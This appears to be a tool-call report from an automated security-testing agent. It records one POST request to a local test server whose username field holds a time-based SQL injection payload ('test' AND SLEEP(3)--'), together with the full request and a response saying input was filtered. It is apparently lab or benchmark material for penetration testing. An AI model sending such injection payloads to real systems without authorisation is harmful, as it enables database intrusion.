# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Call ID**: 3EcK2XlkbjM3vRfErOHxndpP783

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=test' AND SLEEP(3)--
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (284 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 35
Content-Type: application/x-www-form-urlencoded

username=test%27+AND+SLEEP%283%29--
[info] remote 127.0.0.1:8080 is open
[info] dns: 146ns, connect: 306.508µs, server: 5.020132ms, total: 5.813656ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:284] saved to /home/djx/yakit-projects/temp/http-request-2795972228.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-2957646249.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 07:36:50 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
